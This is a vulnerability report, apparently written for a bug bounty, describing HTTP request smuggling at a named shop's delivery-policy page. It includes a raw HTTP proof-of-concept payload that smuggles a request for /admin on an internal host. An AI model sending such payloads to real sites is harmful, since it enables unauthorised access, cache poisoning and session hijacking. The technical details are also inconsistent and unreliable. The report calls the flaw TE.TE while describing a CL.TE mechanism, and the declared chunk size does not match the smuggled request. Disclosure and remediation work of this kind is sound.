```markdown
## Summary
A high-severity HTTP Request Smuggling vulnerability (TE.TE desync) was identified at `https://www.lenshub.shop/delivery-policy`. By obfuscating the `Transfer-Encoding` header (e.g., adding a space before the colon), the front-end and back-end servers disagree on which header to process, enabling request smuggling.

## Steps to Reproduce
1. Send the following crafted request to the target endpoint using a tool like Burp Suite or `netcat`.
2. Observe that the server processes the smuggled prefix request, causing a desync in subsequent connections.
3. Confirm the desync by sending a follow-up request and noting the response time or unexpected behavior (e.g., 404 for a valid path).

## Impact
An attacker can:
- Poison the socket between front-end and back-end servers, causing subsequent requests to be processed as part of the smuggled request.
- Bypass security controls (e.g., WAF, authentication) by injecting arbitrary headers or request methods.
- Perform cache poisoning, session hijacking, or cross-site scripting (XSS) via reflected input in the smuggled request.

## Proof of Concept (payload in code block)
```http
POST /delivery-policy HTTP/1.1
Host: www.lenshub.shop
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding : chunked

1a
GET /admin HTTP/1.1
Host: internal.lenshub.shop
X-Ignore: X

0

```
*Note: The obfuscated `Transfer-Encoding : chunked` (space before colon) causes the front-end to ignore it, while the back-end interprets it, leading to desync.*

## Suggested Fix
- Strictly validate `Transfer-Encoding` headers: reject requests with multiple or malformed `Transfer-Encoding` values (e.g., extra spaces, tabs, or line feeds).
- Use HTTP/2 to eliminate header parsing ambiguities.
- Configure the front-end server to normalize or reject ambiguous headers before forwarding to the back-end.

## Severity Justification
**High** – This vulnerability allows request smuggling, which can lead to severe impacts such as session hijacking, cache poisoning, and bypassing authentication/authorization controls. The attack is straightforward to execute and does not require authentication.
```